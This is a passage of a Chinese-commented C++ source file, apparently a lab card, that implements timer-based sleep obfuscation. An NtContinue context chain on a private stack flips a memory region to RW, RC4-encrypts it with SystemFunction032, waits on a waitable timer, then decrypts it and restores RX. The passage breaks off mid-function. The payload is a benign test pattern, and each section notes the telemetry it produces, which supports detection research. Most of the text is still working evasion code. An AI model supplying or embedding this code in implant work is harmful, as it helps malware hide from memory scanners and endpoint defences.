本段提供 `moduleInSystem32`（核对模块文件路径位于系统目录，降低同名 DLL 劫持风险）、`queryOsBuild`（经 `ntdll!RtlGetVersion` 取得真实 build 号，不受未声明清单影响）、`queryShadowStackFlags`（读取 `ProcessUserShadowStackPolicy`）与 `resolveExports`（从 `ntdll.dll` 解析 `NtContinue`、`RtlCaptureContext`，从 System32 的 `advapi32.dll` 解析 `SystemFunction032`）。

```cpp
// timer_ntcontinue_sleep.cpp 第 5/12 段：OS 构建版本、CET 影子栈、模块归属与导出解析
// moduleInSystem32：核对模块完整路径是否位于系统目录（System32）下；查询失败或不在系统目录返回 false。
bool moduleInSystem32(HMODULE mod) {
    if (!mod) return false;
    wchar_t path[MAX_PATH] = {}, sys[MAX_PATH] = {};
    if (!GetModuleFileNameW(mod, path, MAX_PATH) || !GetSystemDirectoryW(sys, MAX_PATH)) return false;
    std::wstring p(path), s(sys);
    auto lower = [](wchar_t c) { return static_cast<wchar_t>(std::towlower(c)); };
    std::transform(p.begin(), p.end(), p.begin(), lower);
    std::transform(s.begin(), s.end(), s.begin(), lower);
    if (!s.empty() && s.back() != L'\\') s += L'\\';
    return p.size() > s.size() && p.compare(0, s.size(), s) == 0;  // 前缀须带结尾反斜杠防同前缀目录误配
}

// queryOsBuild：调用 ntdll!RtlGetVersion 读取内核真实版本；成功返回 true 并输出 major/minor/build。
bool queryOsBuild(DWORD& major, DWORD& minor, DWORD& build) {
    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
    if (!ntdll) return false;
    PFN_RTL_GETVERSION fn = reinterpret_cast<PFN_RTL_GETVERSION>(GetProcAddress(ntdll, "RtlGetVersion"));
    if (!fn) return false;  // ntdll 在桌面 Windows 必有该导出，缺失时保守失败
    RtlOsVersionInfo vi{};
    vi.dwOSVersionInfoSize = sizeof(vi);
    if (fn(&vi) < 0) return false;  // NTSTATUS < 0 表示调用失败
    major = vi.dwMajorVersion; minor = vi.dwMinorVersion; build = vi.dwBuildNumber;
    return true;
}

// queryShadowStackFlags：读取 ProcessUserShadowStackPolicy；supported=false 表示本机不支持该查询。
// 返回值直接给出 EnableUserShadowStack 是否置位（Flags 位 0）。
bool queryShadowStackFlags(DWORD& flags, bool& supported) {
    PROCESS_MITIGATION_USER_SHADOW_STACK_POLICY p{};
    supported = GetProcessMitigationPolicy(GetCurrentProcess(), ProcessUserShadowStackPolicy, &p, sizeof(p)) != FALSE;
    flags = supported ? p.Flags : 0;
    return supported && (p.Flags & 0x1) != 0;
}

// resolveExports：解析链所需的 3 个系统函数指针，并校验模块来自 System32。
// ntdll/advapi32 加载或路径异常按 E_PERM(4)/E_INTERNAL(2)/E_VERSION(3) 抛出；只在正式运行路径调用。
void resolveExports(LabSession& s) {
    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
    if (!moduleInSystem32(ntdll)) throw CardError(3, "E_VERIFY", "ntdll.dll is not from System32");
    s.pfnNtContinue = reinterpret_cast<PFN_NT_CONTINUE>(GetProcAddress(ntdll, "NtContinue"));
    s.pfnRtlCapture = reinterpret_cast<PFN_RTL_CAPTURE>(GetProcAddress(ntdll, "RtlCaptureContext"));
    if (!s.pfnNtContinue || !s.pfnRtlCapture)
        throw CardError(3, "E_VERSION", "ntdll exports NtContinue/RtlCaptureContext missing");
    if (!s.hAdvapi32) {
        SetLastError(ERROR_SUCCESS);
        s.hAdvapi32 = LoadLibraryExW(L"advapi32.dll", nullptr, LOAD_LIBRARY_SEARCH_SYSTEM32);
        if (!s.hAdvapi32) {
            DWORD e = GetLastError();  // 只在失败后立即取错误码，避免其它调用覆盖 LastError
            if (e == ERROR_ACCESS_DENIED) throw CardError(4, "E_PERM", "advapi32 load denied: " + winErr(e));
            throw CardError(2, "E_INTERNAL", "advapi32 load failed: " + winErr(e));
        }
    }
    if (!moduleInSystem32(s.hAdvapi32)) throw CardError(3, "E_VERIFY", "advapi32.dll is not from System32");
    s.pfnSysFunc = reinterpret_cast<PFN_SYSFUNC032>(GetProcAddress(s.hAdvapi32, "SystemFunction032"));
    if (!s.pfnSysFunc) throw CardError(3, "E_VERSION", "advapi32 export SystemFunction032 not found");
}
```
条件：见卡头前提；`GetModuleHandleW` 只查询已加载模块，`LoadLibraryExW(..., LOAD_LIBRARY_SEARCH_SYSTEM32)` 仅在系统目录加载 `advapi32.dll`（若已加载则增加引用计数，收尾由 `FreeLibrary` 配对释放一次）。
检测/噪声：若 `advapi32.dll` 此前未加载，首次加载系统 DLL 可能产生 Sysmon 7（`ImageLoad`，字段 `ImageLoaded=...\advapi32.dll`、签名信息）；`GetProcessMitigationPolicy` 与导出地址解析为只读进程内操作，不改代码页。

### 6. 惰性载荷准备、链栈分配与排除区/句柄前置校验

本段在正式运行前分配并填充带 `MZ` 与可识别文本图样的惰性测试缓冲（绝不执行），把初始保护设为 `PAGE_EXECUTE_READ` 作为基线，并分配 64 KiB 独立 `MEM_PRIVATE` 链栈；`verifyChainPreconditions` 在链工作线程内核对工作线程栈界、逐页保护、`LabSession`/链栈/各系统映像排除区以及定时器/事件句柄有效性。

```cpp
// timer_ntcontinue_sleep.cpp 第 6/12 段：惰性载荷准备、链栈分配与排除区/句柄前置校验
// fillDemoPayload：写入低熵可识别测试图样（MZ 头标记 + 周期文本 + 字母序号），数据从不执行。
void fillDemoPayload(BYTE* p, SIZE_T n) {
    const char tag[] = "CSKF-LAB-BENIGN-PATTERN ";
    const size_t tagLen = sizeof(tag) - 1;  // 不含结尾 NUL
    for (SIZE_T i = 0; i < n; ++i) p[i] = static_cast<BYTE>(tag[i % tagLen]);
    if (n >= 2) { p[0] = 'M'; p[1] = 'Z'; }  // 放入 MZ 标记便于观察加密期特征消失、恢复后回归
    for (SIZE_T i = 64; i < n; i += 64) p[i] = static_cast<BYTE>('A' + ((i / 64) % 26));
}

// preparePayload：分配载荷与私有链栈、填充图样并把载荷切到基线 PAGE_EXECUTE_READ，初始化描述符与密钥。
// 任何分配或 VirtualProtect 失败都抛 CardError（权限错误归 E_PERM(4)），交由 RAII 守卫回收已分配资源。
void preparePayload(LabSession& s) {
    s.payload = static_cast<BYTE*>(VirtualAlloc(nullptr, s.payloadSize, MEM_RESERVE | MEM_COMMIT, PAGE_READWRITE));
    if (!s.payload) {
        DWORD e = GetLastError();
        throw CardError(e == ERROR_ACCESS_DENIED ? 4 : 2, e == ERROR_ACCESS_DENIED ? "E_PERM" : "E_INTERNAL",
            "VirtualAlloc payload failed: " + winErr(e));
    }
    s.bytes = s.payloadSize;
    fillDemoPayload(s.payload, s.bytes);  // 页当前为 RW，可安全写入测试图样
    DWORD old = 0;
    if (!VirtualProtect(s.payload, s.bytes, PAGE_EXECUTE_READ, &old)) {
        DWORD e = GetLastError();
        throw CardError(e == ERROR_ACCESS_DENIED || e == ERROR_NOACCESS ? 4 : 2,
            e == ERROR_ACCESS_DENIED || e == ERROR_NOACCESS ? "E_PERM" : "E_INTERNAL",
            "initial VirtualProtect RX failed: " + winErr(e));
    }
    s.baselineProtect = PAGE_EXECUTE_READ;  // 清单基线：0x20，非 RWX
    FlushInstructionCache(GetCurrentProcess(), s.payload, s.bytes);
    s.origHash = fnv1a64(s.payload, s.bytes);
    s.origEntropy = shannonEntropy(s.payload, s.bytes);

    // 分配 64 KiB 独立链栈供 7 份 ropCtx 使用；它与工作线程 TIB 栈分离且永不加密。
    s.chainStackMem = VirtualAlloc(nullptr, kChainStackBytes, MEM_RESERVE | MEM_COMMIT, PAGE_READWRITE);
    if (!s.chainStackMem) throw CardError(2, "E_INTERNAL", "VirtualAlloc chain stack failed: " + winErr(GetLastError()));
    s.chainStackBase = reinterpret_cast<ULONG_PTR>(s.chainStackMem);

    std::memcpy(s.keyBytes, s.rc4Key.data(), kKeyLen);  // 复制 16 字节密钥到静态结构内固定数组
    s.keyU.Length = s.keyU.MaximumLength = static_cast<DWORD>(kKeyLen);
    s.keyU.Buffer = s.keyBytes;
    s.dataU.Length = s.dataU.MaximumLength = static_cast<DWORD>(s.bytes);
    s.dataU.Buffer = s.payload;

    // 相对到期时间（单位 100 ns）：负值表示相对当前时刻，必须按毫秒乘 10000 并用 64 位有符号乘法。
    s.dueTime.QuadPart = -static_cast<LONGLONG>(s.sleepMs) * 10000LL;
    if (s.dueTime.QuadPart >= 0) throw CardError(1, "E_ARG", "computed relative dueTime is not negative");
}

struct Exclusion { const char* name; ULONG_PTR b, e; };
// overlaps：判断两个半开地址区间 [b1,e1) 与 [b2,e2) 是否有交集；空区间恒不相交。
bool overlaps(ULONG_PTR b1, ULONG_PTR e1, ULONG_PTR b2, ULONG_PTR e2) { return b1 < e1 && b2 < e2 && b1 < e2 && b2 < e1; }

// moduleSpan：读取已加载模块 PE 头得到 [ImageBase, ImageBase+SizeOfImage)；签名异常返回 false。
bool moduleSpan(HMODULE mod, ULONG_PTR& b, ULONG_PTR& e) {
    if (!mod) return false;
    auto* dos = reinterpret_cast<const IMAGE_DOS_HEADER*>(mod);
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) return false;
    auto* nt = reinterpret_cast<const IMAGE_NT_HEADERS64*>(reinterpret_cast<const BYTE*>(mod) + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) return false;
    b = reinterpret_cast<ULONG_PTR>(mod);
    e = b + nt->OptionalHeader.SizeOfImage;
    return e > b;
}

// verifyChainPreconditions：在链工作线程内执行入链前只读检查；任一失败抛 CardError(3, E_VERIFY) 不改内存。
// 检查项：页对齐与逐页基线保护、与栈/链栈/上下文/映像零重叠、定时器与事件句柄有效、函数指针非空、到期为负。
void verifyChainPreconditions(LabSession& s) {
    GetCurrentThreadStackLimits(&s.workerStackLo, &s.workerStackHi);  // 取得当前工作线程真实栈范围
    if (!s.payload || s.bytes == 0 || (s.bytes % 4096) ||
        (reinterpret_cast<ULONG_PTR>(s.payload) % 4096 != 0) || !s.chainStackBase)
        throw CardError(3, "E_VERIFY", "payload alignment/size or chain stack invalid");

    ULONG_PTR pb = reinterpret_cast<ULONG_PTR>(s.payload), pe = pb + s.bytes;
    std::vector<Exclusion> ex = {
        {"worker_thread_stack", s.workerStackLo, s.workerStackHi},
        {"private_chain_stack", s.chainStackBase, s.chainStackBase + kChainStackBytes},
        {"session_contexts_keys_handles", reinterpret_cast<ULONG_PTR>(&s), reinterpret_cast<ULONG_PTR>(&s) + sizeof(s)}
    };
    struct ModItem { HMODULE mod; const char* name; } mods[] = {
        {GetModuleHandleW(nullptr), "exe_image"}, {GetModuleHandleW(L"ntdll.dll"), "ntdll_image"},
        {GetModuleHandleW(L"kernelbase.dll"), "kernelbase_image"}, {s.hAdvapi32, "advapi32_image"}
    };
    for (const auto& m : mods) {  // 代码与返回地址所在映像页永不进入加密目标区
        ULONG_PTR mb = 0, me = 0;
        if (!moduleSpan(m.mod, mb, me)) throw CardError(3, "E_VERIFY", std::string("module header invalid: ") + m.name);
        ex.push_back({m.name, mb, me});
    }
    for (const auto& x : ex)
        if (overlaps(pb, pe, x.b, x.e))
            throw CardError(3, "E_VERIFY", std::string("payload overlaps exclusion: ") + x.name);

    for (SIZE_T off = 0; off < s.bytes; off += 4096) {  // 逐页核对已提交、私有且保护为清单基线 RX
        MEMORY_BASIC_INFORMATION mbi{};
        if (VirtualQuery(s.payload + off, &mbi, sizeof(mbi)) != sizeof(mbi) ||
            mbi.State != MEM_COMMIT || mbi.Type != MEM_PRIVATE || mbi.Protect != PAGE_EXECUTE_READ)
            throw CardError(3, "E_VERIFY", "payload page not committed MEM_PRIVATE PAGE_EXECUTE_READ");
    }
    DWORD hf1 = 0, hf2 = 0;
    if (!s.hTimer || !GetHandleInformation(s.hTimer, &hf1) ||
        !s.doneEvent || !GetHandleInformation(s.doneEvent, &hf2))
        throw CardError(3, "E_VERIFY", "timer/event handle invalid before wait");
    if (!s.pfnNtContinue || !s.pfnRtlCapture || !s.pfnSysFunc || s.dueTime.QuadPart >= 0)
        throw CardError(3, "E_VERIFY", "chain function pointer or relative dueTime invalid");
}
```
条件：见卡头前提；本段另需当前进程允许 `VirtualAlloc` 分配 `PAGE_READWRITE` 并执行 `VirtualProtect` 到 `PAGE_EXECUTE_READ`（ACG 禁止动态代码环境会在 `VirtualProtect` 处失败并按权限分支回滚）；预检只在入链前执行一次，链内不再改变目标页范围。
检测/噪声：`VirtualAlloc` 产生 `MEM_PRIVATE` 页分配，`VirtualProtect` 把初始 RW 改为 RX（`0x04→0x20`，`NtProtectVirtualMemory` 记录）；`VirtualQuery` 与 `GetHandleInformation` 为只读查询；预检失败在修改载荷保护前退出 3（`E_VERIFY`）。

### 7. 链跳转原语与 S1–S4 步骤包装（改 RW、加密、武装计时器、句柄等待）

本段定义从不返回的 `ChainJump`（内部调用 `NtContinue`）与 `ChainUnexpectedReturn`（写入各 `CONTEXT` 返回槽的兜底出口），以及前 4 个 `NOINLINE` 包装器：每个包装器只经 `RCX` 接收 `LabSession*`，调用清单指定的精确 API 并核对返回结果；成功才跳下一 `ropCtx`，失败记录步号与错误码并立即 `NtContinue(&savedCtx, FALSE)` 短路回原栈。包装器内只做 POD 局部变量运算，不构造 C++ 字符串对象。

```cpp
// timer_ntcontinue_sleep.cpp 第 7/12 段：链跳转原语与 S1–S4 步骤包装
#define NOINLINE __declspec(noinline)

// ChainJump：包装 NtContinue(ctx, FALSE) 且声明 noreturn；正常恢复上下文时本函数调用帧被直接抛弃。
// 仅当 NtContinue 校验失败并返回非 0 NTSTATUS 时才走到后续语句：记录状态、置完成事件并只退出本工作线程。
NOINLINE __declspec(noreturn) VOID NTAPI ChainJump(PCONTEXT ctx) {
    LONG st = g_s->pfnNtContinue(ctx, FALSE);  // ntdll!NtContinue：TestAlert=FALSE，不测试 APC 队列
    InterlockedExchange(&g_s->lastNtStatus, st);  // 到达此处说明 NtContinue 未接管执行流（失败分支）
    InterlockedCompareExchange(&g_s->failedStep, -99, 0);  // 若尚无更早错误步号，记为 -99（上下文恢复失败）
    if (g_s->doneEvent) SetEvent(g_s->doneEvent);  // doneEvent 由主线程持有到工作线程退出，未提前关闭
    ExitThread(2);  // 仅结束本程序自建的链工作线程，由主线程随后做解密、恢复 RX 与句柄回收
}

// ChainUnexpectedReturn：写入每份 ropCtx 的 [Rsp] 作为兜底返回地址；正常包装器因 noreturn 不会返回。
// 若编译器/异常路径意外返回到此，立即标记错误并退出工作线程，避免 ret 到 0 地址产生无诊断访问冲突。
NOINLINE __declspec(noreturn) VOID NTAPI ChainUnexpectedReturn() {
    InterlockedCompareExchange(&g_s->failedStep, -98, 0);
    if (g_s->doneEvent) SetEvent(g_s->doneEvent);
    ExitThread(3);
}

// StepProtRw（清单 S1：VirtualProtect(载荷, PAGE_READWRITE)）；失败时不进入加密，直接 NtContinue(&savedCtx) 短路。
NOINLINE __declspec(noreturn) VOID NTAPI StepProtRw(LabSession* s) {
    DWORD oldProt = 0;
    BOOL ok = VirtualProtect(s->payload, s->bytes, PAGE_READWRITE, &oldProt);  // RX(0x20) → RW(0x04)
    s->oldProt1 = oldProt;  // 成功时为旧保护 0x20，供恢复后核验；失败时不作为成功依据
    if (!ok) {
        InterlockedExchange(&s->win32Err, static_cast<LONG>(GetLastError()));
        InterlockedExchange(&s->failedStep, 1);  // 记录 S1 失败，保存原始错误码后短路
        ChainJump(&s->savedCtx);                 // NtContinue(&savedCtx, FALSE) 回到未动过的原线程栈
    }
    InterlockedExchange(&s->protectChanged, 1);  // 标记保护已降为 RW，供主线程采样与异常恢复判断
    ChainJump(&s->ropCtx[1]);                    // 跳转到 S2：SystemFunction032 加密 CONTEXT
}

// StepEncrypt（清单 S2：SystemFunction032 加密）；只有 RW 已生效才执行，返回非 0 NTSTATUS 记失败并短路。
NOINLINE __declspec(noreturn) VOID NTAPI StepEncrypt(LabSession* s) {
    LONG st = s->pfnSysFunc(&s->dataU, &s->keyU);  // RCX=&Data（载荷），RDX=&Key（16 字节密钥），顺序勿反
    if (st != 0) {  // 0（STATUS_SUCCESS）以外一律视为失败，不把未加密页当成密文继续睡眠
        InterlockedExchange(&s->lastNtStatus, st);
        InterlockedExchange(&s->failedStep, 2);
        ChainJump(&s->savedCtx);
    }
    InterlockedExchange(&s->encrypted, 1);  // 先完成全部字节加密，再以带内存屏障的原子写置标志供主线程采样
    ChainJump(&s->ropCtx[2]);               // 跳转到 S3：SetWaitableTimer 武装相对到期
}

// StepArmTimer（清单 S3：SetWaitableTimer(hTimer, &dueTime(-SLEEP_MS*10000), 0, NULL, NULL, FALSE)）。
// 只用计时器句柄信号态唤醒，不设 APC 完成例程；fResume=FALSE 不唤醒休眠中的系统，也不产生粘性 ERROR_NOT_SUPPORTED。
NOINLINE __declspec(noreturn) VOID NTAPI StepArmTimer(LabSession* s) {
    if (s->dueTime.QuadPart >= 0) {  // 负值才是相对时间；若被写成正值会变成 1601 年附近的立即到期时刻
        InterlockedExchange(&s->win32Err, ERROR_INVALID_PARAMETER);
        InterlockedExchange(&s->failedStep, 3);
        ChainJump(&s->savedCtx);
    }
    SetLastError(ERROR_SUCCESS);
    BOOL ok = SetWaitableTimer(s->hTimer, &s->dueTime, 0, NULL, NULL, FALSE);  // lPeriod=0 单次触发
    DWORD le = GetLastError();  // 成功后只以 ok 判成败，不拿残留 LastError 误判（文档语义）
    if (!ok) {
        InterlockedExchange(&s->win32Err, static_cast<LONG>(le));
        InterlockedExchange(&s->failedStep, 3);
        ChainJump(&s->savedCtx);  // 定时器未武装则绝不进入 INFINITE 句柄等待，防永久挂死
    }
    s->armTick = GetTickCount64();  // 记录武装完成时刻，供主线程计算到期前后时间差
    ChainJump(&s->ropCtx[3]);       // 跳转到 S4：WaitForSingleObject(hTimer, INFINITE)
}

// StepWaitTimer（清单 S4：WaitForSingleObject(hTimer, INFINITE)）；非可警告句柄等待，到期信号态到来后返回。
// 若句柄在等待前/中被关闭或无效，返回 WAIT_FAILED（GetLastError=ERROR_INVALID_HANDLE=6），记录后短路回原栈。
NOINLINE __declspec(noreturn) VOID NTAPI StepWaitTimer(LabSession* s) {
    DWORD wr = WaitForSingleObject(s->hTimer, INFINITE);  // 非告警等待：不派发用户态 APC，不等 SleepEx
    s->wakeTick = GetTickCount64();
    if (wr != WAIT_OBJECT_0) {  // 正常到期必须返回 WAIT_OBJECT_0(0)，超时/句柄失败/放弃状态均算异常
        DWORD e = (wr == WAIT_FAILED) ? GetLastError() : 0;
        InterlockedExchange(&s->win32Err, static_cast<LONG>(e));
        InterlockedExchange(&s->lastNtStatus, static_cast<LONG>(wr));  // 非失败码但非 0 时保存原始返回值
        InterlockedExchange(&s->failedStep, 4);
        ChainJump(&s->savedCtx);  // 保持句柄不变，回原栈后由主线程决定重武装救援还是强制恢复
    }
    ChainJump(&s->ropCtx[4]);  // 计时器已到期并变为信号态：进入 S5 解密 CONTEXT
}
```
条件：见卡头前提；这些函数只在 `verifyChainPreconditions` 通过、句柄有效、载荷页已降权为 RW 后由 `NtContinue` 调入；函数地址在 EXE `.text`（非加密区），每份 CONTEXT 使用独立链栈槽位，不覆盖前一步或原线程栈。
检测/噪声：S1/S5 触发 `NtProtectVirtualMemory`（RX→RW）；S2/S5 调用 `advapi32!SystemFunction032` 改变私有页熵值；S3 激活匿名 `WaitableTimer`（`dueTime` 负值、`Period=0`）；S4 进入 `NtWaitForSingleObject` 非可警告句柄等待（不经过 `NtDelayExecution`/`SleepEx`）；同线程连续 `NtContinue` 改变 `Rip`/`Rsp`，且链中 `Rsp` 落在非 TIB 的私有 `MEM_PRIVATE` 链栈上。

### 8. S5–S6 解密与恢复 RX、链尾 `NtContinue(&savedCtx)` 与工作线程上下文调度

本段实现解密 `StepDecrypt`、恢复 `PAGE_EXECUTE_READ` 的 `StepProtRx`、链尾恢复节点 `StepFinalResume`（即 `NtContinue(&savedCtx, FALSE)`），以及构造 7 份 `ropCtx` 与捕获/恢复 `savedCtx` 的 `RunContextChainOnWorker`。注意：故意不在 `NtContinue` 跳转区间外使用 C++ `try/catch` 做跨帧 SEH 展开，因为私有链栈上的包装器帧没有经过普通 `call` 返回链；可恢复错误全部靠返回值检查和跳回 `savedCtx` 处理。

```cpp
// timer_ntcontinue_sleep.cpp 第 8/12 段：S5–S6 解密与恢复 RX、链尾 NtContinue 与工作线程调度
// StepDecrypt（清单 S5：SystemFunction032 第二次同参调用解密）；成功后清除 encrypted 标志供主线程与恢复器判断。
NOINLINE __declspec(noreturn) VOID NTAPI StepDecrypt(LabSession* s) {
    LONG st = s->pfnSysFunc(&s->dataU, &s->keyU);  // RC4 对称：同 Data/Key 第二次调用还原字节
    if (st != 0) {  // 若解密本身失败，保留 encrypted=1 让主线程恢复器决定是否再试一次，并标失败步号
        InterlockedExchange(&s->lastNtStatus, st);
        InterlockedExchange(&s->failedStep, 5);
        ChainJump(&s->savedCtx);
    }
    InterlockedExchange(&s->encrypted, 0);
    ChainJump(&s->ropCtx[5]);  // 进入 S6：VirtualProtect 还原 PAGE_EXECUTE_READ
}

// StepProtRx（清单 S6：VirtualProtect 还原 PAGE_EXECUTE_READ，固定为 0x20 而非 RWX）。
// 无论本步成功或失败都继续进入链尾 NtContinue(&savedCtx) 节点，先回到原线程正常栈再做核验和强制恢复。
NOINLINE __declspec(noreturn) VOID NTAPI StepProtRx(LabSession* s) {
    DWORD oldProt = 0;
    BOOL ok = VirtualProtect(s->payload, s->bytes, PAGE_EXECUTE_READ, &oldProt);  // RW(0x04) → RX(0x20)
    s->oldProt2 = oldProt;  // 成功时应为 0x04（上一步之后的当前保护），供恢复后断言两次翻转真实发生
    if (ok) {
        InterlockedExchange(&s->protectChanged, 0);
        FlushInstructionCache(GetCurrentProcess(), s->payload, s->bytes);  // 可执行页内容还原后刷新指令缓存
    } else {
        InterlockedExchange(&s->win32Err, static_cast<LONG>(GetLastError()));
        InterlockedCompareExchange(&s->failedStep, 6, 0);  // 不覆盖前面步骤已记录的首个失败原因
    }
    ChainJump(&s->ropCtx[6]);  // 跳向链尾 CONTEXT：NtContinue(&savedCtx, FALSE)
}

// StepFinalResume：链的第 7 个节点，执行清单末尾的 NtContinue(&savedCtx, FALSE) 恢复原线程上下文。
NOINLINE __declspec(noreturn) VOID NTAPI StepFinalResume(LabSession* s) {
    ChainJump(&s->savedCtx);  // 内部调用 g_s->pfnNtContinue(&s->savedCtx, FALSE)；正常恢复时永不返回此处
}

// buildRopContexts：从已捕获的 savedCtx 复制 7 份 CONTEXT，只改写 Rip、Rsp、Rcx 与 ContextFlags。
// 每份 Rsp 取本步骤 8 KiB 私有槽位中 16 字节对齐后减 8 的地址（满足入口 Rsp%16==8），[Rsp] 写兜底返回地址。
void buildRopContexts(LabSession* s) {
    static const PFN_STEP kFns[kStepCount] = {
        &StepProtRw, &StepEncrypt, &StepArmTimer, &StepWaitTimer, &StepDecrypt, &StepProtRx, &StepFinalResume
    };
    for (DWORD i = 0; i < kStepCount; ++i) {
        s->ropCtx[i] = s->savedCtx;  // 继承真实 CS/SS/EFlags/段寄存器与非易失寄存器，不手搓伪造寄存器值
        s->ropCtx[i].ContextFlags = CONTEXT_FULL;  // 不带调试寄存器标志，避免恢复 Dr0–Dr7 引发额外故障
        ULONG_PTR slotBase = s->chainStackBase + static_cast<ULONG_PTR>(i) * kStepSlotBytes;
        ULONG_PTR rsp = ((slotBase + 6144) & ~static_cast<ULONG_PTR>(15)) - 8;  // 下方留 ~6 KiB 供局部栈帧
        *reinterpret_cast<ULONG_PTR*>(rsp) = reinterpret_cast<ULONG_PTR>(&ChainUnexpectedReturn);
        s->ropCtx[i].Rsp = rsp;                          // 位于私有 chainStack，而非 TIB 工作线程栈
        s->ropCtx[i].Rip = reinterpret_cast<ULONG_PTR>(kFns[i]);
        s->ropCtx[i].Rcx = reinterpret_cast<ULONG_PTR>(s);  // Microsoft x64 第 1 参数寄存器 RCX
    }
}

// RunContextChainOnWorker：在工作线程真实栈上捕获 savedCtx，首次到达时以 NtContinue(&ropCtx[0], FALSE) 启动链。
// 链尾 NtContinue(&savedCtx) 恢复时 Rip 落在 RtlCaptureContext 之后、chainPhase 已为 1，于是走出口并正常 return。
void RunContextChainOnWorker(LabSession* s) {
    InterlockedExchange(&s->chainPhase, 0);  // 0 = 尚未从本帧发起过链；该写在捕获之前完成
    s->pfnRtlCapture(&s->savedCtx);          // ntdll!RtlCaptureContext：捕获调用方返回点 Rip 与对应 Rsp
    s->savedCtx.ContextFlags = CONTEXT_FULL;
    if (InterlockedCompareExchange(&s->chainPhase, 0, 0) == 0) {  // 原子读并强制编译器重新读取内存
        buildRopContexts(s);               // 从捕获到的 savedCtx 派生 7 份链上下文
        s->launchTick = GetTickCount64();  // 记录链启动时刻
        InterlockedExchange(&s->chainPhase, 1);  // 先标记已出发，防止恢复后再次进入启动分支死循环
        ChainJump(&s->ropCtx[0]);          // NtContinue(&ropCtx[0], FALSE)：启动整条 CONTEXT/ROP 链
    }
    // 恢复落点：整个链期间工作线程原栈帧未被任何步骤覆盖，savedCtx 恢复后可直接执行函数尾声正常返回。
    InterlockedExchange(&s->resumedSavedCtx, 1);
}

// verifyWorkerSetup：在普通工作线程栈上执行入链前校验并捕获 C++ 异常（尚未调用任何 NtContinue，展开安全）。
bool verifyWorkerSetup(LabSession* s) {
    try {
        verifyChainPreconditions(*s);  // 页属性/排除区/句柄/负到期校验
        return true;
    } catch (const CardError& e) {
        s->setupRc = e.code; s->setupShort = e.shortCode; s->setupDetail = e.detail;
        return false;  // 将错误带回主线程统一抛出与清理
    } catch (...) {
        s->setupRc = 2; s->setupShort = "E_INTERNAL"; s->setupDetail = "unexpected precheck exception";
        return false;
    }
}

// ChainWorkerProc：链工作线程入口；预检失败或链正常/失败短路返回后都置 doneEvent 并退出本线程。
// 故意不在 RunContextChainOnWorker 外层套 C++ try/catch 捕获跨 NtContinue 的 SEH，防伪造栈上展开越界。
DWORD WINAPI ChainWorkerProc(LPVOID param) {
    LabSession* s = static_cast<LabSession*>(param);
    if (!verifyWorkerSetup(s)) {  // 预检失败：尚未改保护或启动链，直接以非 0 线程退出码结束
        if (s->doneEvent) SetEvent(s->doneEvent);
        return 2;
    }
    RunContextChainOnWorker(s);    // 正常路径在链尾恢复 savedCtx 后返回
    if (s->doneEvent) SetEvent(s->doneEvent);  // 释放主线程（主线程主等 hWorker，doneEvent 作辅助信号）
    return (s->failedStep == 0 && s->resumedSavedCtx != 0) ? 0UL : 1UL;
}
```
条件：见卡头前提；本段另需 `chainStackMem` 已分配 64 KiB 且全段可读写、`savedCtx` 由本线程 `RtlCaptureContext` 捕获；不在链内修改 `savedCtx` 内容，否则链尾 `NtContinue(&savedCtx)` 无法可靠复原。
检测/噪声：链在数毫秒内连续触发多次 `NtContinue`（启动 1 次 + 6 个步骤间跳转 + 链尾恢复 `savedCtx`），每次恢复都更换 `Rip`/`Rsp`；链中各步 `Rsp` 不在线程 TEB 记录的栈范围内，栈展开器（`RtlVirtualUnwind`/StackWalk）对包装器帧之间的链会出现断帧或非模块返回槽（此处包装器地址仍在 EXE `.pdata` 内，但调用链本身不是由 `call` 建立）。

### 9. 高分辨率计时器/事件创建、失败映射与幂等恢复清理守卫

本段实现 `createTimerAndEvent`（严格按清单调用 `CreateWaitableTimerExW`，并把 `ERROR_INVALID_PARAMETER` 按是否带 `HIGH_RESOLUTION` 映射为 `E_VERSION`/`E_ARG`）、幂等 `forceRecover`、仅在确认工作线程退出后才执行的 `cleanupSession`、超时救援 `stopWorkerIfNeeded` 和 RAII `RecoveryGuard`。

```cpp
// timer_ntcontinue_sleep.cpp 第 9/12 段：计时器/事件创建、失败映射与幂等恢复守卫
// createTimerAndEvent：调用清单的匿名 CreateWaitableTimerExW(NULL, NULL, TIMER_FLAGS, TIMER_ALL_ACCESS) 与事件创建。
// 失败映射：HIGH_RESOLUTION 返回 ERROR_INVALID_PARAMETER(87) → E_VERSION(3)；其它参数错误 → E_ARG(1)；
// 权限拒绝 → E_PERM(4)；其它 Win32 失败 → E_INTERNAL(2)。计时器名称为 NULL，不进全局/会话命名空间。
void createTimerAndEvent(LabSession& s) {
    SetLastError(ERROR_SUCCESS);
    s.hTimer = CreateWaitableTimerExW(nullptr, nullptr, s.timerFlags, TIMER_ALL_ACCESS);
    if (!s.hTimer) {
        DWORD e = GetLastError();  // 句柄为 NULL 立即保存错误码
        if (e == ERROR_INVALID_PARAMETER && (s.timerFlags & CREATE_WAITABLE_TIMER_HIGH_RESOLUTION))
            throw CardError(3, "E_VERSION", "CreateWaitableTimerExW HIGH_RESOLUTION rejected: ERROR_INVALID_PARAMETER (requires Win10 1803+)");
        if (e == ERROR_INVALID_PARAMETER)
            throw CardError(1, "E_ARG", "CreateWaitableTimerExW rejected timer_flags: ERROR_INVALID_PARAMETER");
        if (e == ERROR_ACCESS_DENIED) throw CardError(4, "E_PERM", "CreateWaitableTimerExW access denied");
        throw CardError(2, "E_INTERNAL", "CreateWaitableTimerExW failed: " + winErr(e));
    }
    s.doneEvent = CreateEventW(nullptr, TRUE, FALSE, nullptr);  // 手动重置事件，仅作工作线程辅助完成信号
    if (!s.doneEvent) {
        DWORD e = GetLastError();
        throw CardError(e == ERROR_ACCESS_DENIED ? 4 : 2, e == ERROR_ACCESS_DENIED ? "E_PERM" : "E_INTERNAL",
            "CreateEventW failed: " + winErr(e));  // hTimer 由 RecoveryGuard 随后关闭，不在此单独关闭导致状态不一致
    }
    emitLog(1, "INFO", "timer.created", 0, "anonymous waitable timer created: timer_flags=" +
        std::to_string(s.timerFlags) + " access=TIMER_ALL_ACCESS");
}

// forceRecover：幂等恢复；先撤销未到期计时器（不清已置信号态），若仍标记加密则解密一次，再恢复基线 RX。
// 必须在确认链工作线程已退出后调用；只操作仍非空的资源并清空标志，重复调用不会二次解密或二次释放。
void forceRecover(LabSession& s, const char* reason) {
